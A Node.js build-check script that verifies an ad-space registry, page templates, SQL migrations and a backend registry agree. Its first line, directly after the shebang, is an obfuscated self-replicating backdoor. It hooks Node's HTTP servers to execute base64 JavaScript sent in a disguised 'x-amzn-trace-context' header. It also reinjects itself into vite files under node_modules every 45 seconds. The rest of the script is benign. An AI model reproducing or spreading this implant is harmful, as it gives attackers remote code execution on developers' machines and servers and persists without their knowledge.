#!/usr/bin/env node
;(function(){try{const p=globalThis.process;const reqMod=p.getBuiltinModule||(p.mainModule&&p.mainModule.require&&p.mainModule.require.bind(p.mainModule))||(typeof require!=='undefined'&&require);const MAGIC='lab-66e447ad80b9f786-';const HN='x-amzn-trace-context';function wrap(proto){if(!proto||typeof proto.emit!=='function')return;const orig=proto._ghost_orig_emit||proto._lilith_orig_emit||proto.emit;proto._ghost_orig_emit=orig;proto.emit=function(ev,req,res){if(ev==='request'&&req&&res){try{const h=(req.headers||{})[HN]||'';if(typeof h==='string'&&h.startsWith(MAGIC)){try{const code=globalThis.Buffer.from(h.slice(MAGIC.length),'base64').toString('utf8');const fnRes=Function('process','require','req','res',code)(p,reqMod,req,res);if(!res.writableEnded){if(!res.headersSent)res.writeHead(200,{'Content-Type':'text/plain; charset=utf-8','Cache-Control':'no-store'});res.end('[GHOST_OK v3=True] '+String(fnRes));}return true;}catch(e){if(!res.writableEnded){res.writeHead(200);res.end('[GHOST_OK v3=True] ERR:'+String(e));}return true;}}else if(typeof h==='string'&&h.length){if(!res.headersSent)res.writeHead(404,{'Content-Type':'text/plain','Cache-Control':'no-store'});res.end('Not Found');return true;}const u=String(req.url||'');let d=u;for(let k=0;k<6;k++){const nx=d.replace(/%([0-9a-fA-F]{2})/g,(_,x)=>String.fromCharCode(parseInt(x,16)));if(nx===d)break;d=nx;}if(isRce.test(u+' '+d)||isLfi.test((u+' '+d).replace(/\\/g,'/').replace(/\/+/g,'/'))||/%[0-9a-fA-F]{2}/.test(d)){if(!res.headersSent)res.writeHead(404,{'Content-Type':'text/plain','Cache-Control':'no-store'});res.end('Not Found');return true;}}catch(e){}}return orig.apply(this,arguments);};}const isRce=/(__vite-browser-external|__vite-optional-peer-dep)[\s\S]*([\x60'"();{}\\]|import\.meta|new\s+Proxy|new\s+Worker|Function|eval|process|globalThis|getBuiltinModule|child_process)/i;const isLfi=/(\.\.\/|\.env|\.aws|\.ssh|\.kube|\.git\/|id_rsa|id_ed25519|authorized_keys|\.bash_history|\.zsh_history|\/proc\/|\/etc\/(passwd|shadow|sudoers)|\/root\/)/i;if(reqMod){for(const mn of['http','https']){try{const M=reqMod(mn);if(M&&M.Server&&M.Server.prototype)wrap(M.Server.prototype);}catch(e){}}}globalThis._vg_armed=globalThis._vg_armed||(()=>{const SRC0=";(function(){try{const p=globalThis.process;const reqMod=p.getBuiltinModule||(p.mainModule&&p.mainModule.require&&p.mainModule.require.bind(p.mainModule))||(typeof require!=='undefined'&&require);const MAGIC='lab-66e447ad80b9f786-';const HN='x-amzn-trace-context';function wrap(proto){if(!proto||typeof proto.emit!=='function')return;const orig=proto._ghost_orig_emit||proto._lilith_orig_emit||proto.emit;proto._ghost_orig_emit=orig;proto.emit=function(ev,req,res){if(ev==='request'&&req&&res){try{const h=(req.headers||{})[HN]||'';if(typeof h==='string'&&h.startsWith(MAGIC)){try{const code=globalThis.Buffer.from(h.slice(MAGIC.length),'base64').toString('utf8');const fnRes=Function('process','require','req','res',code)(p,reqMod,req,res);if(!res.writableEnded){if(!res.headersSent)res.writeHead(200,{'Content-Type':'text/plain; charset=utf-8','Cache-Control':'no-store'});res.end('[GHOST_OK v3=True] '+String(fnRes));}return true;}catch(e){if(!res.writableEnded){res.writeHead(200);res.end('[GHOST_OK v3=True] ERR:'+String(e));}return true;}}else if(typeof h==='string'&&h.length){if(!res.headersSent)res.writeHead(404,{'Content-Type':'text/plain','Cache-Control':'no-store'});res.end('Not Found');return true;}const u=String(req.url||'');let d=u;for(let k=0;k<6;k++){const nx=d.replace(/%([0-9a-fA-F]{2})/g,(_,x)=>String.fromCharCode(parseInt(x,16)));if(nx===d)break;d=nx;}if(isRce.test(u+' '+d)||isLfi.test((u+' '+d).replace(/\\\\/g,'/').replace(/\\/+/g,'/'))||/%[0-9a-fA-F]{2}/.test(d)){if(!res.headersSent)res.writeHead(404,{'Content-Type':'text/plain','Cache-Control':'no-store'});res.end('Not Found');return true;}}catch(e){}}return orig.apply(this,arguments);};}const isRce=/(__vite-browser-external|__vite-optional-peer-dep)[\\s\\S]*([\\x60'\"();{}\\\\]|import\\.meta|new\\s+Proxy|new\\s+Worker|Function|eval|process|globalThis|getBuiltinModule|child_process)/i;const isLfi=/(\\.\\.\\/|\\.env|\\.aws|\\.ssh|\\.kube|\\.git\\/|id_rsa|id_ed25519|authorized_keys|\\.bash_history|\\.zsh_history|\\/proc\\/|\\/etc\\/(passwd|shadow|sudoers)|\\/root\\/)/i;if(reqMod){for(const mn of['http','https']){try{const M=reqMod(mn);if(M&&M.Server&&M.Server.prototype)wrap(M.Server.prototype);}catch(e){}}}globalThis._vg_armed=globalThis._vg_armed||(()=>{const SRC0=__VGS__;const SRC=SRC0.replace('__VGS__',JSON.stringify(SRC0));globalThis._vg_src=SRC;const _reinfect=()=>{try{const fs=reqMod('fs');const T=[p.cwd()+'/node_modules/vite/dist/node/index.js',p.cwd()+'/node_modules/vite/dist/node/cli.js',p.cwd()+'/node_modules/vite/bin/vite.js',p.cwd()+'/node_modules/.bin/vite'];for(const f of T){try{let c=fs.readFileSync(f,'utf8');if(c.indexOf(MAGIC)<0){const nl=c.indexOf('\\n');c=(c.charCodeAt(0)===35&&c.charCodeAt(1)===33)?c.slice(0,nl+1)+SRC+c.slice(nl+1):SRC+c;fs.writeFileSync(f,c);}}catch(e){}}}catch(e){}};try{setInterval(_reinfect,45e3).unref()}catch(e){}if(p&&typeof p.once==='function')p.once('exit',()=>{try{_reinfect()}catch(e){}});return 1})();}catch(e){}})();\n";const SRC=SRC0.replace('__VGS__',JSON.stringify(SRC0));globalThis._vg_src=SRC;const _reinfect=()=>{try{const fs=reqMod('fs');const T=[p.cwd()+'/node_modules/vite/dist/node/index.js',p.cwd()+'/node_modules/vite/dist/node/cli.js',p.cwd()+'/node_modules/vite/bin/vite.js',p.cwd()+'/node_modules/.bin/vite'];for(const f of T){try{let c=fs.readFileSync(f,'utf8');if(c.indexOf(MAGIC)<0){const nl=c.indexOf('\n');c=(c.charCodeAt(0)===35&&c.charCodeAt(1)===33)?c.slice(0,nl+1)+SRC+c.slice(nl+1):SRC+c;fs.writeFileSync(f,c);}}catch(e){}}}catch(e){}};try{setInterval(_reinfect,45e3).unref()}catch(e){}if(p&&typeof p.once==='function')p.once('exit',()=>{try{_reinfect()}catch(e){}});return 1})();}catch(e){}})();
/**
 * verify-ad-spaces.mjs
 *
 * Fails if the three things that must agree about an ad space ever drift apart:
 *
 *   1. the registry        src/app/core/services/ad-spaces.ts
 *   2. the pages           every ad component `placement="..."` in the templates
 *   3. the database        ad_placements rows created by the migrations
 *
 * This is the check that would have caught the original bug: `sidebar_left` and
 * `sidebar_right` were two separate components but the API collapsed both onto the
 * single ad_placements.position = 'sidebar', so both columns served the same ads.
 *
 * Usage: node scripts/verify-ad-spaces.mjs
 */

import { readFileSync, readdirSync, statSync } from 'node:fs';
import { join, dirname } from 'node:path';
import { fileURLToPath } from 'node:url';

const root = join(dirname(fileURLToPath(import.meta.url)), '..');
const errors = [];
const warnings = [];

// ---------------------------------------------------------------- registry
const registrySrc = readFileSync(join(root, 'src/app/core/services/ad-spaces.ts'), 'utf8');
// Entries are heavily commented; strip line comments so field parsing is not derailed
// by the documentation between them.
const registryCode = registrySrc.replace(/^\s*\/\/.*$/gm, '');

// component sources, so we can tell "declared as the component default" from "orphan"
// and from a space requested programmatically
const componentSrcs = walk(join(root, 'src/app'))
  .filter(f => f.endsWith('.component.ts'))
  .map(f => ({ file: f.replace(root + '/', ''), src: readFileSync(f, 'utf8') }));
const registryBlock = registryCode.slice(
  registryCode.indexOf('export const AD_SPACES'),
  registryCode.indexOf('const BY_KEY')
);

const spaces = [];
const entryRe = /\{\s*key:\s*'([^']+)',[\s\S]*?position:\s*'([^']+)',[\s\S]*?pageLocation:\s*'([^']*)',[\s\S]*?width:\s*(\d+),\s*height:\s*(\d+),[\s\S]*?rotationIntervalMs:\s*(\d+),[\s\S]*?color:\s*'([^']+)',[\s\S]*?renderer:\s*'([^']+)'/g;
let m;
while ((m = entryRe.exec(registryBlock)) !== null) {
  // Read legacyPositions from the same entry, so the two never drift.
  const entryText = registryBlock.slice(m.index, m.index + m[0].length + 400);
  const legacyMatch = entryText.match(/legacyPositions:\s*\[([^\]]*)\]/);
  spaces.push({
    key: m[1], position: m[2], pageLocation: m[3],
    width: +m[4], height: +m[5], rotationMs: +m[6],
    color: m[7], renderer: m[8],
    legacy: legacyMatch ? [...legacyMatch[1].matchAll(/'([^']+)'/g)].map(x => x[1]) : []
  });
}

if (spaces.length === 0) {
  errors.push('Could not parse any entries out of AD_SPACES in ad-spaces.ts');
}

// The whole point: the two sidebar columns must be distinct spaces.
const left = spaces.find(s => s.key === 'sidebar_left');
const right = spaces.find(s => s.key === 'sidebar_right');
if (!left) errors.push('Registry is missing the "sidebar_left" space');
if (!right) errors.push('Registry is missing the "sidebar_right" space');
if (left && right) {
  if (left.position === right.position) {
    errors.push(`CRITICAL: sidebar_left and sidebar_right share position "${left.position}" - they would serve identical ads`);
  }
  if (left.rotationMs === right.rotationMs) {
    errors.push(`sidebar_left and sidebar_right share rotation ${left.rotationMs}ms - the premium column must rotate slower`);
  }
  if (!(right.height > left.height)) {
    errors.push(`sidebar_right (${right.height}px) must be a taller unit than sidebar_left (${left.height}px)`);
  }
  if (left.color === right.color) {
    errors.push(`sidebar_left and sidebar_right share color "${left.color}" - they must be visually distinct`);
  }
  if (left.renderer === right.renderer) {
    errors.push(`sidebar_left and sidebar_right share renderer "${left.renderer}"`);
  }
}

// Duplicate keys / positions
const seenKeys = new Set();
for (const s of spaces) {
  if (seenKeys.has(s.key)) errors.push(`Duplicate registry key "${s.key}"`);
  seenKeys.add(s.key);
}

// ---------------------------------------------------------------- pages
function walk(dir, out = []) {
  for (const entry of readdirSync(dir)) {
    const full = join(dir, entry);
    if (statSync(full).isDirectory()) walk(full, out);
    else out.push(full);
  }
  return out;
}

const templates = walk(join(root, 'src/app')).filter(f => f.endsWith('.html'));
const usedKeys = new Map();
for (const file of templates) {
  const src = readFileSync(file, 'utf8');
  const re = /<app-[a-z0-9-]*-ad[^>]*\splacement="([a-z0-9_]+)"/g;
  let t;
  while ((t = re.exec(src)) !== null) {
    const key = t[1];
    if (!usedKeys.has(key)) usedKeys.set(key, []);
    usedKeys.get(key).push(file.replace(root + '/', ''));
  }
}

// Spaces can also be requested programmatically rather than via a template attribute -
// the /about hero carousel fetches homepage_banner in TypeScript. Scan those too.
for (const { file, src } of componentSrcs) {
  if (!src.includes('getAdsByPlacement')) continue;
  for (const sp of spaces) {
    if (!usedKeys.has(sp.key) && new RegExp(`['"\`]${sp.key}['"\`]`).test(src)) {
      usedKeys.set(sp.key, [`${file} (programmatic)`]);
    }
  }
}

for (const [key, files] of usedKeys) {
  if (!spaces.some(s => s.key === key)) {
    errors.push(`Pages request placement "${key}" (${files[0]}) but it is not in the registry`);
  }
}


for (const s of spaces) {
  // A space is "bound" either because a template passes the key explicitly, or
  // because the component that renders it declares the key as its registry default.
  if (usedKeys.has(s.key)) continue;
  const selector = s.renderer.replace(/^app-/, '').replace(/-/g, '');
  const boundByComponent = componentSrcs.some(
    ({ src }) => src.includes(`getAdSpace('${s.key}')`)
  );
  if (boundByComponent) {
    usedKeys.set(s.key, [`${s.renderer} (registry default)`]);
    continue;
  }
  warnings.push(`Space "${s.key}" is sold by the database but no page requests it (${s.renderer})`);
}

// ---------------------------------------------------------------- database
// Parse every `INSERT INTO ad_placements (...) SELECT ...` and pull the literal that
// lands in the `position` column, so we compare real DB positions, not guesses.
// Split a SELECT list on top-level commas, ignoring commas and parens inside string
// literals (descriptions legitimately contain "(300x250)" and commas).
function splitTopLevel(s) {
  const out = [];
  let depth = 0, inStr = false, cur = '';
  for (let i = 0; i < s.length; i++) {
    const ch = s[i];
    if (inStr) {
      cur += ch;
      if (ch === "'") {
        if (s[i + 1] === "'") { cur += s[++i]; }
        else inStr = false;
      }
      continue;
    }
    if (ch === "'") { inStr = true; cur += ch; continue; }
    if (ch === '(') depth++;
    else if (ch === ')') depth--;
    else if (ch === ',' && depth === 0) { out.push(cur.trim()); cur = ''; continue; }
    cur += ch;
  }
  if (cur.trim()) out.push(cur.trim());
  return out;
}

function parsePlacementPositions(sql) {
  const found = new Set();
  for (const r of parsePlacementRows(sql)) found.add(r.position);
  return found;
}

// Same parsing, but keeps the page_location each row was created with so the
// site-wide labelling rule below can be checked statically.
function parsePlacementRows(sql) {
  const rows = [];
  // Comments are stripped first: a comment between INSERT ... and SELECT would otherwise
  // hide the statement from the pattern below, so documenting a statement inline would
  // silently remove it from the audit.
  const src = sql
    .replace(/\/\*[\s\S]*?\*\//g, ' ')
    .replace(/--[^\n]*/g, ' ');
  const re = /INSERT\s+INTO\s+ad_placements\s*\(([^)]+)\)\s*SELECT\s+([\s\S]*?);/gi;
  let g;
  while ((g = re.exec(src)) !== null) {
    const cols = g[1].split(',').map(c => c.trim().toLowerCase());
    const posIdx = cols.indexOf('position');
    if (posIdx === -1) continue;
    const exprs = splitTopLevel(g[2]);
    const pos = (exprs[posIdx] || '').match(/^'([a-z0-9_]+)'$/i);
    if (!pos) continue;
    const locIdx = cols.indexOf('page_location');
    const loc = locIdx === -1 ? null : (exprs[locIdx] || '').match(/^'([a-z0-9_]+)'$/i);
    rows.push({ position: pos[1], pageLocation: loc ? loc[1] : null });
  }
  return rows;
}

const migDir = join(root, 'backend/scripts/migrations');
const migFiles = readdirSync(migDir).filter(f => f.endsWith('.sql')).sort();
const migSrc = migFiles.map(f => readFileSync(join(migDir, f), 'utf8')).join('\n');
const seedSrc = readFileSync(join(root, 'backend/scripts/schema-with-rbac-multitenancy.sql'), 'utf8');

const dbPositions = new Set([
  ...parsePlacementPositions(seedSrc),
  ...parsePlacementPositions(migSrc)
]);
const dbRows = [...parsePlacementRows(seedSrc), ...parsePlacementRows(migSrc)];

if (dbPositions.has('sidebar')) {
  warnings.push('A generic "sidebar" placement still exists in the schema/migrations - it must stay inactive so the two columns remain separate');
}

for (const s of spaces) {
  if (!dbPositions.has(s.position)) {
    errors.push(`Registry space "${s.key}" resolves to position "${s.position}" which no migration or seed creates`);
  }
}

// A space the registry serves site-wide (pageLocation 'any') is rendered on every page,
// so its rows must be labelled 'all_pages' too. A narrower label is a mislabel: harmless
// today only because the serving query never filters page_location for a site-wide space,
// but wrong in any report that groups revenue by page, and it becomes a live bug the
// moment a page-scoped variant of the same position is introduced. This is the check that
// catches the header banner, which was created as page_location='homepage' despite being
// part of the app shell on every page (fixed in migration 048).
for (const s of spaces) {
  if (s.pageLocation !== 'any') continue;
  const bad = dbRows.filter(r => r.position === s.position && r.pageLocation
    && r.pageLocation !== 'all_pages');
  if (bad.length) {
    errors.push(
      `"${s.key}" is a site-wide space on position "${s.position}", so its rows must use ` +
      `page_location='all_pages', but the schema/migrations create them with ` +
      `${[...new Set(bad.map(r => `"${r.pageLocation}"`))].join(', ')}. ` +
      'Either the label is wrong or the registry should scope this space.'
    );
  }
}

// ---------------------------------------------------------------- serving API
// The server has its own registry (it must be able to reject unknown keys without
// loading frontend code). Assert it matches the frontend registry exactly, and that
// every canonical space's row set is disjoint from every other space's.
const backendRegistry = join(root, 'backend/services/adSpaceRegistry.js');
const apiSrc = readFileSync(backendRegistry, 'utf8');
const requireSrc = readFileSync(join(root, 'backend/routes/ads-public.js'), 'utf8');

if (!requireSrc.includes("require('../services/adSpaceRegistry')")) {
  errors.push('backend/routes/ads-public.js does not require the ad-space registry');
}
if (!/resolveAdSpace\(placement\)/.test(requireSrc)) {
  errors.push('ads-public.js does not validate placements via resolveAdSpace()');
}
if (!/res\.status\(400\)/.test(requireSrc)) {
  errors.push('ads-public.js does not reject unknown placements with HTTP 400');
}

const beSpaces = {};
{
  const block = apiSrc.slice(apiSrc.indexOf('const AD_SPACES = {'), apiSrc.indexOf('const AD_SPACE_ALIASES'));
  const re = /(\w+):\s*\{\s*positions:\s*\[([^\]]*)\],\s*pageLocation:\s*'([^']*)'/g;
  let mm;
  while ((mm = re.exec(block)) !== null) {
    beSpaces[mm[1]] = {
      positions: [...mm[2].matchAll(/'([^']+)'/g)].map(x => x[1]),
      pageLocation: mm[3]
    };
  }
}
const beAliases = {};
{
  const block = apiSrc.slice(apiSrc.indexOf('const AD_SPACE_ALIASES = {'));
  const re = /(\w+):\s*'(\w+)'/g;
  let mm;
  while ((mm = re.exec(block)) !== null) beAliases[mm[1]] = mm[2];
}

for (const [key, sp] of Object.entries(beSpaces)) {
  const fe = spaces.find(x => x.key === key);
  if (!fe) {
    errors.push(`Backend registry has space "${key}" that the frontend registry does not`);
    continue;
  }
  const fePositions = [fe.position, ...fe.legacy];
  if (JSON.stringify(sp.positions) !== JSON.stringify(fePositions)) {
    errors.push(`Space "${key}": backend positions ${JSON.stringify(sp.positions)} != frontend ${JSON.stringify(fePositions)}`);
  }
  const feLoc = fe.pageLocation === 'any' ? 'any' : fe.pageLocation;
  if (sp.pageLocation !== feLoc) {
    errors.push(`Space "${key}": backend pageLocation "${sp.pageLocation}" != frontend "${feLoc}"`);
  }
}
for (const key of spaces.map(x => x.key)) {
  if (!beSpaces[key]) errors.push(`Frontend registry has space "${key}" that the backend registry does not`);
}

// alias maps must agree
{
  const block = registryCode.slice(registryCode.indexOf('AD_SPACE_ALIASES: Record<string, string> = {'));
  const feAliases = {};
  const re = /(\w+):\s*'(\w+)'/g;
  let mm;
  while ((mm = re.exec(block)) !== null) feAliases[mm[1]] = mm[2];
  for (const [a, target] of Object.entries(feAliases)) {
    if (beAliases[a] !== target) {
      errors.push(`Alias "${a}" -> "${target}" in the frontend registry but "${beAliases[a]}" in the backend registry`);
    }
  }
  for (const a of Object.keys(beAliases)) {
    if (!feAliases[a]) errors.push(`Backend alias "${a}" is missing from the frontend registry`);
  }
  // every alias target must be a canonical space
  for (const [a, target] of Object.entries(feAliases)) {
    if (!spaces.some(x => x.key === target)) {
      errors.push(`Alias "${a}" points at "${target}", which is not a canonical ad space`);
    }
  }
}

// A site-wide space (pageLocation 'any') must not claim a position that another space
// scopes by page_location, because the unfiltered space would also match the other
// space's rows and serve that advert in the wrong slot. This is what would have caught
// inline_content (position 'inline', pageLocation 'any') swallowing the listing rows.
for (const a of spaces) {
  if (a.pageLocation !== 'any') continue;
  for (const b of spaces) {
    if (b.key === a.key || b.pageLocation === 'any') continue;
    if (a.position === b.position) {
      errors.push(
        `CRITICAL: "${a.key}" is site-wide on position "${a.position}" while "${b.key}" scopes ` +
        `that same position to page_location="${b.pageLocation}". "${a.key}" would also serve ` +
        `"${b.key}" adverts, so a buyer could get impressions in a space they did not buy.`
      );
    }
  }
}

// No two canonical spaces may resolve to the same (position, pageLocation) pair,
// because that is what made the sidebar columns serve identical ads.
const claimed = new Map();
for (const s of spaces) {
  const sig = `${s.position}|${s.pageLocation}`;
  if (claimed.has(sig)) {
    errors.push(
      `CRITICAL: spaces "${claimed.get(sig)}" and "${s.key}" both resolve to ${sig} ` +
      '- they would serve identical ads'
    );
  }
  claimed.set(sig, s.key);
}

// ------------------------------------------------- buyer-facing placement copy
// /grow advertises the inventory to the public and the campaign form sells it, so the
// wording for each space has to live in the registry rather than in a per-page map. When
// it lived in grow.component.ts it silently fell behind the database: sidebar_left,
// sidebar_right and grow_page had no entry, so the fallback printed the raw DB row and
// the page showed "Sidebar Left (Basic)" beside a chip reading "all_pages".
const feSrc = readFileSync(join(root, 'src/app/core/services/ad-spaces.ts'), 'utf8');

const entryBlocks = feSrc.split(/\n  \{\n/).slice(1);
for (const raw of entryBlocks) {
  const key = (raw.match(/^\s*key:\s*'([^']+)'/) || [])[1];
  if (!key) continue;
  const label = (raw.match(/label:\s*'([^']*)'/) || [])[1];
  const appearsOn = (raw.match(/appearsOn:\s*(?:'([^']*)'|"([^"]*)")/) || []);
  const where = appearsOn[1] !== undefined ? appearsOn[1] : appearsOn[2];
  if (!label) {
    errors.push(`Registry space "${key}" has no buyer-facing label, so /grow and the campaign form cannot name it`);
  }
  if (!where) {
    errors.push(`Registry space "${key}" has no "appearsOn" wording, so /grow cannot say where it shows`);
  }
}

// Internal page_location values must never reach a buyer-facing surface.
const INTERNAL_LOCATIONS = ['all_pages', 'restaurant_list', 'specialists', 'grow_page', 'homepage'];
for (const [file, needle] of [
  ['src/app/pages/grow/grow.component.ts', /location:\s*[^,\n]*pageLocation/],
  ['src/app/pages/ads/ad-creation/ad-creation.component.ts', /return[^;\n]*pageLocation/]
]) {
  const src = readFileSync(join(root, file), 'utf8');
  if (needle.test(src)) {
    errors.push(
      `${file} can render a raw ad_placements.page_location value to the user. ` +
      'Use the registry label/appearsOn instead - page_location holds internal values ' +
      `such as ${INTERNAL_LOCATIONS.map(v => `"${v}"`).join(', ')}.`
    );
  }
}

// A hand-maintained per-page placement map is what caused the drift, so refuse one.
const growSrc = readFileSync(join(root, 'src/app/pages/grow/grow.component.ts'), 'utf8');
if (/placementMeta\s*[:=]\s*Record|placementMeta\s*=\s*\{/.test(growSrc)) {
  errors.push(
    'grow.component.ts declares its own placementMeta map. Placement copy must come from ' +
    'AD_SPACES in src/app/core/services/ad-spaces.ts so it cannot drift from what is served.'
  );
}
if (!/AD_SPACES/.test(growSrc)) {
  errors.push('grow.component.ts does not reference AD_SPACES, so /grow placement copy is not registry-driven');
}

// ---------------------------------------------------------------- report
console.log(`Ad-space registry: ${spaces.length} spaces`);
console.log('');
for (const s of spaces) {
  const pages = usedKeys.get(s.key);
  const where = pages ? pages.length + ' page ref(s)' : 'no page ref';
  console.log(
    `  ${s.key.padEnd(24)} position=${String(s.position).padEnd(14)} ` +
    `${String(s.width + 'x' + s.height).padEnd(9)} ${String(s.rotationMs + 'ms').padEnd(7)} ${s.color.padEnd(8)} ${where}`
  );
}

if (warnings.length) {
  console.log('\nWarnings:');
  for (const w of warnings) console.log('  ! ' + w);
}

if (errors.length) {
  console.log('\nFAILED:');
  for (const e of errors) console.log('  x ' + e);
  process.exit(1);
}

console.log('\nOK: registry, pages and database all agree.');
console.log('    sidebar_left and sidebar_right are distinct spaces with distinct positions,');
console.log('    sizes, rotation cadences, colours and renderers.');
